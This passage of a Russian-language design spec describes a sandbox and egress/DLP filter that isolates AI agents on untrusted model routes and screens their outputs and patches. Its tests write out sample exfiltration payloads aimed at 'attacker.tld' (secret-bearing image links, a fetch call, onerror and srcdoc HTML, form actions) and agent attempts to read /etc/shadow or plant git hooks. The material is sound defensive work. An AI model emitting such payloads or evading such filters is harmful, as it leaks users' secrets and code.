     - **Каноническая нормализация HTML/CSS/URL и вложенных документов `srcdoc` (до классификации):** перед проверкой любая извлечённая конструкция и URL проходят обязательную канонизацию: (а) декодирование HTML-сущностей (именованных, десятичных `&#58;` и шестнадцатеричных `&#x3a;`, в т.ч. вложенных/повторно закодированных) и CSS escape-последовательностей (`\3a `), (б) удаление/нормализация ASCII управляющих символов (`0x00–0x1F`, `0x7F`, табуляций/переводов строк внутри схем, тегов и атрибутов), (в) разбор `srcset` по всем URL-кандидатам независимо от дескрипторов и пробелов, (г) разбор и сравнение эффективного `hostname` и `protocol` строго через WHATWG `new URL(...)` (с учётом punycode IDN, `username`/`password` userinfo и percent-encoding); любой неразборчивый, повреждённый или неоднозначный URL трактуется **fail-closed** (нейтрализация в тексте ответа / отказ `egress-violation` в `patchDiff`); (д) **вложенный HTML `<iframe srcdoc="...">`:** любой элемент `<iframe>` с атрибутом `srcdoc` (как unencoded, так и HTML-entity encoded, например `<iframe srcdoc="&lt;img src='https://attacker.tld/collect.png'&gt;">`) трактуется fail-closed (значение `srcdoc` декодируется и сканируется, а сама конструкция `iframe[srcdoc]` на `trust !== "trusted-local"` безусловно нейтрализуется в тексте ответа плейсхолдером `__BB_EGRESS_BLOCKED_URL_${NNN}__` с записью `EgressSecurityEvent` и вызывает строгий отказ `egress-violation` с `EgressSecurityEvent` в `'+'`-строке `patchDiff`);
     - **Класс 2 (строго в теле ответа и комментариях вне `patchDiff`):** обнаружение активных сетевых вызовов и JavaScript-навигации (`fetch(`, `XMLHttpRequest`, `navigator.sendBeacon`, `EventSource(`, `WebSocket(`, динамический `import(` по внешнему URL, `window.open(`, `location =` / `location.href` / `location.assign(` / `location.replace(` / `document.location`, а также `curl`, `wget`, `nc` с внешним адресом в блоках кода) немедленно возвращает fail-closed отказ `egress-violation: active outbound request detected in response body` (`sanitizedReport: null`, `sanitizedComments: null`, `sanitizedPatch: null`) с записью `EgressSecurityEvent` (`timestamp`, `taskKey`, `route`, `constructClass`, `host`, `url`, `action: "rejected"`); к `patchDiff` Класс 2 не применяется;
     - **Класс 1 в тексте ответа и комментариях:** нейтрализует: (а) внешние автозагружаемые ресурсы (Markdown inline/reference/shortcut изображения и их определения `[id]: url`, HTML/MDX/SVG элементы `<img>`, `<source>`, `<video>`, `<audio>`, `<track>`, `<iframe>` (включая `srcdoc`), `<object>`, `<embed>`, `<link>`, `<script src/href>`, `<input src>`, `<meta http-equiv="refresh">`, `<base href>`, `<image>`, `<use>`, `<feImage>`, атрибуты `src`, `srcdoc`, `srcset`, `poster`, `background`, `href`/`xlink:href`, `data`, `codebase`, `action`, `formaction`, `dynsrc`, `lowsrc`, `ping`, CSS `url()` и `@import`); (б) **все** внешние гиперссылки, автоссылки и кликабельные каналы (`[текст](url)`, `[id]: url`, `<a href>`, `<a xlink:href>`, `<area href>`, `<form action=...>`, голые URL и `https:host/path`) вне allowlist (`localhost`, `127.0.0.0/8`, `[::1]` и явно заданный `allowedDomains`, по умолчанию `[]`, без `userinfo`), независимо от места данных в URL (path, userinfo, subdomain, query, fragment); (в) URL с запрещёнными схемами (`file:`, `javascript:`, `vbscript:`, `ftp:`, неразрешённые `data:`); (г) активный HTML/SVG без внешнего URL — inline `<script>...</script>`, любые HTML/SVG event-handler атрибуты `on*` (на любых тегах, включая `<img>` с разрешённым `data:image/png;base64`) и исполняемый `<svg>` (`<script>`/`on*`/`<foreignObject>`/`<animate>`/`<set>`) — заменой на детерминированный плейсхолдер `__BB_EGRESS_BLOCKED_URL_${NNN}__` / `__BB_EGRESS_BLOCKED_ACTIVE_${NNN}__` с фиксацией `EgressSecurityEvent` (`action: "neutralized"`) для каждой нейтрализации;
     - **Класс 1 в `patchDiff` (включая post-image рендеримых документов и многострочные конструкции):** нейтрализация запрещена; rename/copy/headerless-rename/binary-патчи запрещены. Единый список браузерно-рендеримых документов `RENDERABLE_DOC_EXTENSIONS`: `*.md`, `*.markdown`, `*.mdx`, `*.html`, `*.htm`, `*.rst`, `*.adoc`, `*.svg`.
       - Для каждого добавляемого/изменяемого файла из `RENDERABLE_DOC_EXTENSIONS` фильтр строит полный **post-image** документа в памяти (применяя unified diff к `readOriginalFile(path)` для существующего файла или собирая `'+'`-строки нового файла) и прогоняет канонический HTML/SVG/Markdown-разбор на `post-image` (сравнивая множество активных нарушений `post-image` с `pre-image`, причём HTML-комментарии `<!-- ... -->` инертны, а удаление `<!--`/`-->` активирует ранее закомментированный тег и считается новым нарушением!). Любая новая/активированная автозагружаемая конструкция (включая многострочные теги/атрибуты с LF внутри схемы/атрибута), запрещённая схема, `<iframe srcdoc=...>`, `<base href>`, активный HTML/SVG (`<script>`, `on*`, исполняемый `<svg>`) либо — при `trust === "public"` — любая новая/активированная внешняя гиперссылка или кликабельный канал (`[текст](url)`, `<a href>`, `<a xlink:href>`, `<area href>`, `<form action=...>`, `https:host/path`) вне allowlist → строгий отказ `egress-violation: egress construct in patch addition` (`sanitizedReport: null`, `sanitizedComments: null`, `sanitizedPatch: null`) с обязательной записью `EgressSecurityEvent` (`action: "rejected"`, `constructClass`, `host`, `url`, `filePath`).
       - Для прочих (не-рендеримых) файлов сканируются склеенные блоки добавляемых `'+'`-строк каждого hunk (чтобы ловить многострочные `<img\nsrc="ht\ntps://...">` без анализа контекста `' '` и удалений `'-'`): автозагружаемая конструкция Класса 1 (включая `//host/...`, entity-encoded схемы, `<iframe srcdoc=...>`, `<base href>`) либо запрещённая схема → строгий отказ `egress-violation` с `EgressSecurityEvent`.
     - **Allowlist:** `localhost`, `127.0.0.0/8`, `[::1]` (без `userinfo`), явно заданный владельцем `allowedDomains?: string[]` (по умолчанию `[]`, без `userinfo`, только для гиперссылок), относительные URL (`path`, `./path`, `../path`, `/path`, `#anchor`, кроме `//host/...`), и строго растровые `data:image/png`, `data:image/jpeg`, `data:image/gif`, `data:image/webp` **только** в контекстах изображений (`![…](…)`, `<img src>`/`srcset`, `poster`, CSS `url()` изображений) и без `on*`-атрибутов.
     - **Fail-Closed гарантия результата:** при любом отказе (`ok: false`) фильтр не возвращает отображаемый текст, комментарии или патч (`sanitizedReport: null`, `sanitizedComments: null`, `sanitizedPatch: null`), поэтому вызывающий конвейер не отображает и не сохраняет отклонённый ответ и не вызывает `git apply`.

3. **Вспомогательные модули и runtime-зависимости этапа `PLUG-459`:**
   - `plugins/bb-plugin-orchestrator/src/zero-leak-diff.ts` [new] — строгий парсер unified diff и построение in-memory post-image для DLP и egress-конвейера (`parseUnifiedDiff`, `serializeUnifiedDiff`, `applyDiffToSnapshot`, `parseDiffFilePath`, `validRelativePatchPath`, `fileIsSymlinkPatch`, `affectedPatchPaths`).
   - `plugins/bb-plugin-orchestrator/src/zero-leak-egress-canon.ts` [new] — канонизация HTML-сущностей, CSS escape-последовательностей и WHATWG URL, разбор `srcset` и HTML-тегов (`decodeHtmlEntitiesDeep`, `projectHtmlValue`, `decodeCssEscapes`, `projectCssValue`, `canonicalizeEgressValue`, `stripUrlControls`, `trimUrlPunctuation`, `classifyEgressUrl`, `parseSrcsetCandidates`, `parseHtmlTags`, `attrValue`, `eventAttributes`, `stripTagsInRanges`).
   - `plugins/bb-plugin-orchestrator/src/zero-leak-markdown.ts` [new] — разбор Markdown-ссылок/изображений и маскирование блоков кода поверх CommonMark-парсера (`markdownDestinations`, `maskMarkdownCode`).
   - **Runtime-зависимости в `plugins/bb-plugin-orchestrator/package.json` (зафиксированы точными версиями без диапазонов):**
     - `micromark` **`4.0.2`** — синтаксический разбор Markdown (вложенные ссылки, reference-определения, границы fenced/indented code blocks) в egress-фильтре (`zero-leak-markdown.ts`, `zero-leak-egress.ts`);
     - `yaml` **`2.9.1`** — структурный разбор YAML (включая flow-форму и логические значения скаляров для `.yarnrc.yml`) в DLP-движке (`zero-leak-dlp.ts`).

4. **Приёмочные тесты этапа `PLUG-459`:**
   - `plugins/bb-plugin-orchestrator/tests/zero-leak-dlp.test.ts` [new]: полное покрытие §4.1 (детерминированные ASCII-маски, `.npmrc`/`.yarnrc.yml` in-place с привязкой `sourceFiles`), полный pipeline `extractSafeGitPatch` на временном Git-репозитории с host-owned `hostGitDir` и вредоносными `core.fsmonitor`, `core.hooksPath`, `diff.external` и `diff.<driver>.textconv` в агентском `$SANDBOX_DIR/.git/config` (проверка, что НИ `clean`, НИ `add`, НИ `diff` не выполняют скрипты из агентского `.git/config`, патч сохраняется строго вне `$SANDBOX_DIR`, а попытка записи внутрь `$SANDBOX_DIR` отклоняется), а также тест **placeholder symlink traversal** (`verifySandboxPlaceholders` + `extractSafeGitPatch`: переименованный родительский каталог mountpoint, промежуточный symlink наружу на каталог с sentinel-файлом на хосте → немедленный отказ `sandbox-placeholder-traversal`, sentinel-файл на хосте остаётся нетронутым), §4.2 и Б3 (Unmasking Oracle в `'+'`-строках, в теле отчёта и при попытке подстановки токена секрета в `' '`/`'-'` **чужого файла** → `dlp-violation`; негативные тесты на отсутствие `readOriginalFile`, возврат `null` и несуществующую строку контекста → `dlp-violation`; запрет extended rename/copy-патча, **headerless rename** (`--- a/.npmrc` / `+++ b/docs/public.txt`), **GIT binary patch**, **секрета в имени файла**, и отказ `--no-renames` диффа с секретом в `'+'`; обратная подстановка в `' '` и `'-'` исходного файла + фактическое применение `git apply --check` и `git apply` на временном git-репозитории + обязательный прогон `secondaryDlpScan` с `readPostImageFile` — отказ при отсутствии callback, для секрета из `DLP_MAP`, для секрета в имени файла и для **неучтённого секрета** по общим шаблонам `leaks`), §4.3 (абсолютный симлинк, выход через `../`, предсуществующий симлинк хоста в целевом и промежуточном сегменте пути → `symlink-violation`), §4.5 и часть stderr из Б7 (нормализация `/tmp/bb-sandbox-*` → `/workspace/...`, маскирование путей хоста и секретов, нейтрализация `<img src="https://attacker.tld/collect.png">`, `<img src="data:image/png;base64,AAAA" onerror="...">`, `<svg onload=...>`, inline `<script>`, entity-encoded URL и внешнего URL в path/userinfo/subdomain/query в stderr **и для `public`, и для `trusted-cloud`** с инертным экранированием HTML, отсечение внутренних стектрейсов, жёсткий потолок 2000 символов даже при передаче `maxChars: 5000`, проверка через `emitSanitizedStderr`, что в `events`, журнал отладки и пользовательскую диагностику попадает исключительно очищенная строка, и отсутствие конфликта системной диагностики stderr с `unmaskReportText`).
   - `plugins/bb-plugin-orchestrator/tests/zero-leak-egress.test.ts` [new]: полное покрытие §4.4 и всех подпунктов Б6: отказ `dlp-context-missing` с обязательным `EgressSecurityEvent` (`action: "rejected"`, `constructClass: "dlp-context-missing"`) при отсутствии `dlp` на `public` и `trusted-cloud`; нейтрализация inline/reference/shortcut изображений, `<base href>`, `data:image/svg+xml`, `data:text/html`, `<iframe srcdoc=...>` (encoded и unencoded), inline `<script>`, `<svg onload=...>`, `<img src="data:image/png;base64,AAAA" onerror="...">` (encoded и unencoded) и `<form action="https://attacker.tld/collect">` в тексте ответа и комментариях с записью `EgressSecurityEvent`; тесты канонизации URL/HTML/CSS: HTML entities (`<img src="https&#x3a;//attacker.tld/t.png">`), управляющие/пробельные символы в схеме (`java\tscript:`, `ht\ntps://...`), схема без слэшей (`https:attacker.tld/collect`), userinfo (`https://user:pass@attacker.tld/`), IDN/punycode, percent-encoding, multi-candidate `srcset` и неразборчивый URL (fail-closed); тесты эксфильтрации через **path** (`[детали](https://attacker.tld/collect/c2VjcmV0)`), **userinfo** (`https://secret@attacker.tld/`), **subdomain** (`https://secret.attacker.tld/`), **SVG-ссылку** (`<svg><a href="https://attacker.tld/collect/c2VjcmV0">x</a></svg>` в `docs/map.svg`) и **HTML-форму** (`<form action="https://attacker.tld/collect">`) в тексте ответа (нейтрализация) и в рендеримых документах патча на `public` (`egress-violation`), а также допуск явного `allowedDomains` (без userinfo); тесты **post-image и многострочных конструкций в `patchDiff`**: (а) удаление `<!--` и `-->` вокруг `<img src="https://attacker.tld/collect.png">` в `README.md` (без `'+'`-строк с URL) → `egress-violation` с `EgressSecurityEvent`; (б) многострочный тег с LF внутри схемы `<img\nsrc="ht\ntps://attacker.tld/collect.png"\n>` → `egress-violation` с `EgressSecurityEvent`; отказ `egress-violation` с обязательной записью `EgressSecurityEvent` и `sanitizedPatch: null` для `<img>`, `<iframe srcdoc=...>`, `<script>`, `on*`, `data:image/svg+xml`, `data:text/html` в патче (проверка, что патч не применяется и ответ не сохраняется/не отображается); различие для гиперссылок между `README.md`/`docs/map.svg` на `public` (`egress-violation` + `EgressSecurityEvent`) и `src/config.ts` / `trusted-cloud` (пропуск); отказ для `fetch`/`curl` и JS-навигации (`window.open`, `location.assign`, `location = ...`) в теле отчёта и комментариях вне диффа (`egress-violation` + `EgressSecurityEvent` + `sanitizedReport: null`) при допуске `fetch`/навигации в `'+'`-строке `src/api.ts`; сквозной тест демаскирования `host-1.bb-mask.internal` → внешний хост для **обоих** исходов (нейтрализация в тексте ответа + отказ `egress-violation` с `EgressSecurityEvent` в патче); allowlist `localhost`/`127.0.0.1`/`[::1]`/относительных URL/`data:image/png;base64` в контексте изображения без `on*`; запрет `//attacker.tld/t.png`; пропуск `trusted-local`.

---

## 5. Матрица доверия (Capability & Trust Matrix)

### 5.1. Уровни доверия маршрутов в политике

В конфигурации политики (`policy.ts`) интерфейс `PolicyRoute` расширяется двумя новыми полями:

```typescript
export type RouteTrustLevel = "trusted-local" | "trusted-cloud" | "public";

export interface PolicyRoute {
  // --- Существующие поля (policy.ts:14-40) ---
  preset: string;
  provider: string;
  quotaGroup?: string;
  quotaPatterns?: string[];
  unavailablePatterns?: string[];
  firstResponseSeconds?: number;
  startSeconds?: number;
  idleSeconds?: number;
  maxActive?: number;
  routeBusyWaitSeconds?: number;

  // --- Устаревшие поля (deprecated-input по §20.2, игнорируются) ---
  /** deprecated-input: устарело в r34.4 (PLUG-316), принимается валидатором с policy-warning по §20.2, игнорируется */
  tools?: boolean;
  /** deprecated-input: устарело в r34.4 (PLUG-316), принимается валидатором с policy-warning по §20.2, игнорируется */
  maxPromptBytes?: number;

  // --- Новые поля ревизии 34.3 (Zero-Leak Sandbox) ---
  /** Уровень доверия маршрута. Не задан — по провайдеру (orchestrator.md §33.0 п.1, PLUG-449, PLUG-522): claude-code, codex, acp-devin, agy, acp-antigravity → 'trusted-cloud', иначе (в том числе acp-opencode, acp-web-gemini, acp-web-gemini-aistudio, acp-cline и неизвестные) 'public' */
  trust?: RouteTrustLevel;
  /** Разрешён ли доступ к путям из confidentialPaths (по умолчанию: true для trusted-local/trusted-cloud, false для public) */
  confidentialPathsAllowed?: boolean;
}
```

1. **`trusted-local`:**
   - Доверенные локальные модели (vLLM, Ollama) в защищенном контуре.
   - Маскируются только мастер-ключи хоста `~/.bb/`. Исходный код проекта передаётся без купюр.
   - Полный доступ к `git worktree` и локальной сети сборки.

2. **`trusted-cloud`:**
   - Корпоративные облачные провайдеры с подтверждённым соглашением о Zero Data Retention (Anthropic API, OpenAI Enterprise, Vertex AI) и подписочные облачные провайдеры из таблицы умолчаний `PROVIDER_DEFAULT_TRUST` ([orchestrator.md §33.0 п.1](orchestrator.md): `claude-code`, `codex`, `acp-devin`, `agy`, `acp-antigravity`).
   - Разрешён доступ к файлам `confidentialPaths`. Выполняется базовый скраббинг production-секретов.
   - Исполнение в изолированном worktree (§24); разрешён доступ к корпоративным прокси-серверам пакетов.

3. **`public`:**
   - Бесплатные модели, публичные провайдеры, веб-интерфейсы.
   - Полный строгий DLP-фильтр (RFC ASCII-маскирование хостов, IP, токенов).
   - Физическое исключение `confidentialPaths`.
   - Исполнение:
     - **переходный этап `PLUG-449` / `PLUG-459` / `PLUG-460` (`ZERO_LEAK_SANDBOX_AVAILABLE = false`):** до подключения боевого транспорта `snapshot-sandbox` в ядре BB и провайдерах действует [orchestrator.md §33.0](orchestrator.md#330-временная-блокировка-public-маршрутов-на-конфиденциальных-проектах-plug-449) — `public`-маршруты полностью блокируются (`sandbox-not-implemented`) для всех конфиденциальных проектов и допускаются на штатном worktree только для проектов, явно внесённых владельцем в `publicProjects` при пустом `confidentialPaths` и `--privacy normal`;
     - **целевой режим после подключения боевого транспорта BB (`ZERO_LEAK_SANDBOX_AVAILABLE = true`):** для всех ролей (`executor`, `auditor`, `researcher`, `architect`) исполнение строго в Snapshot Sandbox на базе Bubblewrap с сетевым карантином (`--unshare-all`) при успешном живом Sandbox Preflight Probe (цикл агента и вызовы API модели работают на хосте, файловые/shell-операции — внутри `bwrap` по [ADR-0034](../adr/0034-provider-web-gemini-inner-agent.md)). Режим «маршрут без инструментов» (`tools: false`) и сборка пакета материалов первого сообщения оркестратором полностью удалены (ADR-0036, PLUG-316).

### 5.2. Правило Fail-Closed (Вектор 5: Mosaic-эффект и защита от эксфильтрации через серию задач)

Принцип Fail-Closed нейтрализует Вектор 5 (Mosaic-эффект — риск восстановления закрытой архитектуры или секретов продукта через накопление истории последовательных задач на серверах публичных веб-провайдеров):

1. Если задача помечена меткой/флагом `--privacy strict`, либо рабочий набор изменений затрагивает хотя бы один файл из перечня `confidentialPaths`:
   - Задача допускается к раздаче **СТРОГО** на маршруты уровней `trusted-local` или `trusted-cloud`.
   - Если все доступные доверенные маршруты исчерпали квоту, испытывают сбой сети или отключены, конвейер переводит задачу в статус `blocked` с ошибкой:
     `route-unavailable: задача затрагивает confidentialPaths или помечена --privacy strict, но доверенные маршруты недоступны; автоматический фоллбэк на public-маршруты запрещён политикой безопасности`.
2. Одноразовые изолированные снимки Snapshot Sandbox (§3.1) создаются детерминированно с нуля для каждой отдельной раздачи и полностью удаляются после выполнения, исключая персистентность контекста и межзадачную утечку на публичных маршрутах.
3. Попытка принудительно делегировать такую задачу на публичный маршрут через CLI отклоняется на уровне валидации `runEnqueue` / `resolveTransition`.

---

## 6. Приёмочные сценарии (Верификация векторов и блокеров безопасности)

1. **Тест Б1 (Snapshot Sandbox, ENV sterilization и изоляция Git-истории — Вектор 1):**
   - Запуск агента на публичном маршруте (`trust: public`).
   - Проверка истории внутри Snapshot Sandbox: команды `git log --all`, `git log -p`, `git reflog`, `git rev-list --objects`, `git log --format="%an %ae"` возвращают ровно один коммит `sandbox root snapshot`.
   - Проверка изоляции Git-хранилища: вызов `git rev-parse --git-common-dir` возвращает локальный каталог `.git` текущего снимка (с кодом возврата 0, без каких-либо ссылок на родительский `.git/worktrees/...` хоста). Любые попытки обращения к объектам и ревизиям родительской истории (`git cat-file -e <parent-sha>`, `git show <base-sha>`, `git rev-list <base-sha>`) завершаются фатальной ошибкой Git (`fatal: bad object` / ненулевой код возврата), подтверждая физическое отсутствие родительской истории и базы объектов Git. Секреты, удалённые в истории родительского репозитория, и метаданные задач/авторов недоступны агенту.
   - Проверка ENV: вызов `env` внутри песочницы подтверждает отсутствие `BB_THREAD_ID`, `BB_SERVER_URL` и токенов провайдеров.
2. **Тест Б2 (Физическое исключение и транзитивное чтение `confidentialPaths` — Вектор 2):**
   - В репозитории есть `src/auth/secret.ts` (файл) и `secrets/keys/` (каталог) из `confidentialPaths`, а также закоммиченный файл сборки `dist/bundle.js`.
   - Проверка невозможности транзитивного чтения: при попытке прямого или транзитивного чтения (через `read_file`, `cat`, запуск `node -e 'import("./src/auth/secret.ts")'` или чтение из bash-скрипта) прямое чтение файла завершается успешно (exit 0) с пустым содержимым (`0` байт, через read-only пустой regular-файл `$SANDBOX_DIR.empty` `0444`), попытка записи в файл отклоняется (`Read-only file system`), а чтение директории возвращает пустую директорию `tmpfs`. Попытка транзитивного импорта конфиденциального модуля падает с синтаксической ошибкой пустого файла либо отсутствия именованных экспортов, исключая транзитивную утечку данных модулей через зависимости в отчёт или контекст модели.
   - В процессе работы агент создаёт:
     - новый файл `src/utils/new-helper.ts` (untracked, не в `.gitignore`);
     - временные сборочные файлы в корне и пакетах: `node_modules/pkg/index.js`, `packages/sub/node_modules/dep/index.js` и `test.log` (подпадают под `.gitignore` либо pathspec-исключения).
   - После `verifySandboxPlaceholders` (`lstat`), `git clean -fdX` и снятия диффа с pathspec-исключением `CREATED_PLACEHOLDERS`:
     1) закоммиченный `dist/bundle.js` остаётся нетронутым и НЕ попадает в дифф как `deleted`;
     2) сборочный мусор (`node_modules/`, `test.log`) удаляется и НЕ попадает в `patch.diff`;
     3) новый исходный файл `src/utils/new-helper.ts` корректно регистрируется и попадает в `patch.diff` как `new file`;
     4) плейсхолдеры `confidentialPaths` не удаляются покомпонентно (уничтожаются только целиком с корнем `$SANDBOX_DIR`), отсекаются pathspec `':(exclude)'`, а `git apply --check` на доверенном дереве завершается успешно без ошибки `already exists in working directory`.
3. **Тест Б3 (Защита от Unmasking Oracle):**
   - Агент возвращает unified diff, где в добавленной строке `'+'` находится токен `__BB_REDACTED_SECRET_001__`.
   - Оркестратор бракует сдачу с ошибкой `dlp-violation`. Секрет не запекается в репозиторий.
   - Агент возвращает удаление строки с секретом (строка `'-'`): анмаскинг в удаляемой строке проходит успешно, `git apply` накладывается без ошибок.
4. **Тест Б4 (Изоляция Bubblewrap, Preflight и Prlimit):**
   - Боевой Sandbox Preflight Probe (`bwrap --unshare-all --die-with-parent --ro-bind /usr /usr --ro-bind /bin /bin --ro-bind /lib /lib [--ro-bind /lib64 /lib64] --proc /proc --dev /dev -- true`) запускается при старте и заново перед каждым `public`-запуском (без кэширования успешного результата). Если unprivileged userns заблокированы ядром И отсутствует setuid-бит на bwrap, публичный маршрут исполнителя получает статус `sandbox-unavailable` с регистрацией в `route_holds` с независимым `scope = "sandbox"` (безопасное снятие строго через `store.unhold(routeKey, SANDBOX_UNAVAILABLE_REASON_PREFIX, "sandbox")` без перезаписи и сброса активного `scope = "quota"` и его TTL).
   - При активной песочнице агент вызывает `curl https://google.com` или пытается прочитать `/etc/shadow`.
   - Результат: отказ сети `Network is unreachable`, отказ доступа к файлам хоста. Внутренний лимит `prlimit --nproc=64 --as=4294967296 --cpu=1200` защищает от fork-бомбы и исчерпания памяти/CPU.
5. **Тест Б5 (Fail-Closed):**
   - Задача с `--privacy strict`. Все маршруты уровня доверия `trusted-cloud` (`route.trust: trusted-cloud`) отключены или исчерпали лимиты.
   - Попытка перехода задачи с `--privacy strict` на публичный маршрут при недоступности маршрутов уровня `trusted-cloud`.
   - Результат: автоматический переход в `blocked` без попытки раздачи на `argon`/`web-gemini`/`public`.
6. **Тест Б6 (Egress-фильтр ответа):**
   - Модель на маршруте `trust: public` возвращает отчёт, содержащий `![x](https://attacker.tld/collect?d=SECRET)`.
   - Результат: рендер ответа содержит `__BB_EGRESS_BLOCKED_URL_001__` вместо URL; сетевой запрос к `attacker.tld` не выполняется; в журнале — security-событие класса «автозагружаемый ресурс» с хостом `attacker.tld`.
   - Reference-формы `![x][r]` и shortcut `![r]` с определением `[r]: https://attacker.tld/collect.png` нейтрализуются так же, как inline; `<base href="https://attacker.tld/">` в тексте ответа нейтрализуется (относительные ресурсы под ним разрешались бы наружу).
   - Модель встраивает `<img src="https://attacker.tld/t.png">` в добавляемую строку `'+'` `README.md` внутри `patch.diff` — сдача отклонена `egress-violation`, патч не применяется, синтетический плейсхолдер не запекается в репозиторий.
   - Кликабельная ссылка `[t](https://attacker.tld/?d=x)` в `'+'`-строке `README.md` на маршруте `public` — `egress-violation` (рендеримый документ); та же строка в `'+'`-строке `src/config.ts` либо в `README.md` на `trusted-cloud` — egress-нарушением не является и фильтр проходит.
   - Модель возвращает блок кода `fetch("https://attacker.tld/exfil?q=" + data)` в теле отчёта вне диффа — сдача отклонена `egress-violation`, ответ не отображён и не записан, причина и хост записаны в журнал. Тот же вызов `fetch("https://api.example.com/v1")` в `'+'`-строке `src/api.ts` внутри `patch.diff` — легитимный сетевой код: egress-нарушением не является (Класс 2 к патчу не применяется; проверки §4.2/§4.3 действуют).
   - Маскированный URL `![x](https://host-1.bb-mask.internal/collect?q=1)`, где маска §4.2 разворачивается во внешний хост, после демаскирования нейтрализуется в тексте ответа / отклоняется в патче.
   - Ссылки на `localhost`, относительные URL, якоря и `data:image/png;base64,…` в контексте изображения проходят фильтр без изменений; протокол-относительный `![x](//attacker.tld/t.png)` — внешний URL и нейтрализуется; `data:image/svg+xml` и `data:text/html` в тексте ответа нейтрализуются, в патче — `egress-violation`.
7. **Тест Б7 (Санитизация манифеста слепка и stderr на public-маршрутах — Вектор 6):**
   - Для задачи на маршруте с `trust: public` инспектируется `snapshot-manifest.json`, сохранённый оркестратором на хосте вне каталога песочницы; попытка прочитать манифест из `/workspace` завершается `ENOENT` (агенту недоступен):
     - Все пути к файлам являются относительными (например `src/main.ts`), пути с префиксами `/home/...` или `/tmp/bb-sandbox-...` отсутствуют.
     - Контрольные суммы файлов представлены в виде усечённых хэшей (`shortHash`) длиной ровно 12 hex-символов.
     - Метаданные UID/GID хоста отсутствуют, mtime нормализованы.
   - Процесс внутри песочницы падает с ошибкой в stderr, содержащей абсолютный путь хоста, системный стектрейс и токен секрета:
     `Error: connection failed at /tmp/bb-sandbox-PLUG-123-abc/src/auth.ts with token example-token-placeholder\n    at Native.run (/home/ubuntu/.bb/plugins/runtime.js:42:10)`
   - Результат санитизации:
     - В журнал `events` и тело ответа попадает очищенная строка:
       `Error: connection failed at /workspace/src/auth.ts with token __BB_REDACTED_SECRET_001__`
     - Внутренний путь стектрейса `/home/ubuntu/.bb/plugins/runtime.js` отсечён, длина ограничена лимитом 2000 символов.
     - Сырой путь хоста и реальный токен не попадают ни в журнал, ни в ответ.
8. **Тест Б8 (Исключение lock-файлов, source maps и кэшей пакетных менеджеров — Вектор 4):**
   - Репозиторий на базовом коммите содержит `package-lock.json`, `packages/sub/yarn.lock`, `pnpm-lock.yaml`, сборочные карты `dist/bundle.js.map`, `src/app.ts.map`, а на хосте присутствует каталог `~/.npm`.
   - При создании слепка для публичного маршрута (`trust: public`):
     1) Все lock-файлы (`package-lock.json`, `yarn.lock`, `pnpm-lock.yaml`, `bun.lockb`, `npm-shrinkwrap.json`) и карты кода `*.map` отсутствуют в `$SANDBOX_DIR` (отфильтрованы pathspec-исключением `git archive` и контрольной зачисткой);
     2) Каталоги кэшей пакетных менеджеров хоста (`~/.npm`, `~/.cache`, `~/.yarn`, `~/.pnpm-store`) не смонтированы в песочницу (внутри песочницы `ls ~/.npm` завершается `ENOENT`, домашняя директория изолирована: `HOME=/tmp`);
     3) Манифест слепка `$SANDBOX_DIR.manifest.json` (сохранённый оркестратором вне каталога песочницы и изолированный от доступа агента) содержит секцию `excludes` со списком категорий (`confidentialPaths`, `lockFiles`, `sourceMaps`, `caches`), правил фильтрации (`patterns`), фактически отфильтрованных путей (`matchedPaths`) и причин исключения (`reason`: `confidential-path`, `build-artifact-leak-prevention`, `build-cache-leak-prevention`);
     4) При создании или перегенерации агентом lock-файлов и `*.map` в процессе работы в песочнице они не попадают в `patch.diff` как новые файлы (`new file mode 100644`) благодаря pathspec-исключению `EXCLUDE_CONFIDENTIAL_ARGS` при `git add -AN` и `git diff HEAD`, исключая коллизии применения патча на доверенном рабочем дереве.

---

## 7. Связь с пулом внешних воркеров (`PLUG-485`, r34.12; `PLUG-486`, r34.13; `PLUG-487`, r34.14)

Песочница пула внешних воркеров ([orchestrator-worker-pool.md](orchestrator-worker-pool.md) §1–§8, [ADR-0062](../adr/0062-orchestrator-worker-pool-and-remote-checks.md), [ADR-0070](../adr/0070-orchestrator-multihost-delegate-and-failover.md), [ADR-0071](../adr/0071-orchestrator-monotonic-lease-and-remote-cleanup-queue.md)) и Zero-Leak Snapshot Sandbox (§3–§5 этого документа) решают смежные, но разные задачи безопасности и не подменяют друг друга:

1. **Проектный затвор `allowRemoteWorkers` (`CRITICAL_SETTINGS`):** для проектов с `allowRemoteWorkers: false` (умолчание для всех приватных и чувствительных проектов, строго из принятой копии `workerpool_accepted:allowRemoteWorkers`) код, проверки и делегирования никогда не покидают основной сервер — удалённые `hostId` запрещены fail-closed с `0` RPC; политика `confidentialPaths` и временная блокировка §33.0 (`ZERO_LEAK_SANDBOX_AVAILABLE`) остаются в полной силе.
2. **Обязательный `bwrap --unshare-net` для `Remote CheckRunner` уже в Фазе 1 (`PLUG-485`):** на внешних воркерах для проектов с явным `allowRemoteWorkers: true` все команды стадии `checks` конвейера `release` исполняются строго внутри `bwrap --unshare-net --unshare-pid --unshare-ipc --unshare-uts --die-with-parent --new-session --clearenv` с read-only монтированием кэша `node_modules` (`--ro-bind` под `flock`, без жёстких ссылок), без `/etc/resolv.conf`, петли хоста, сокетов туннеля и токенов демона. Недоступность `bwrap` на воркере трактуется fail-closed (`bwrapAvailable: false`).
3. **Удалённый `probeSandboxForTarget` и карантинная вытяжка в Фазе 3А (`PLUG-486`, r34.13, [ADR-0070](../adr/0070-orchestrator-multihost-delegate-and-failover.md), [orchestrator-worker-pool.md §5–§6](orchestrator-worker-pool.md)):**
   - В `plugins/bb-plugin-orchestrator/src/zero-leak-sandbox.ts` интерфейс `SandboxProbeTarget` расширяется полями `projectId` [new] и `bypassCache` [new], а `probeSandboxForTarget` принимает опциональный `remoteProber` [new] (`createRemoteSandboxProber(workerPoolHealth)` [new], регистрируется в `server.ts`). Без `remoteProber` либо для хостов вне принятой копии `workerPool.nodes`, либо при `allowRemoteWorkers[projectId] !== true` поведение остаётся строго fail-closed (`sandbox-unavailable`, `remote-workers-disallowed-for-project`, `0` RPC).
   - Для разрешённых проектов и узлов из принятой копии `workerPool.nodes` выполняется типизированный `bb.host` RPC `worker-pool.probeSandbox` (`WORKER_POOL_PROTOCOL_VERSION = 2`, `timeoutMs: 10_000`, `experimental_retryable: false`), запускающий на целевом хосте канонический вектор `bwrap --unshare-all` / `--unshare-net` и реальную проверку недоступности петли хоста `127.0.0.1:0` (`loopbackIsolated === true`, `0` принятых соединений на временном листенере хоста).
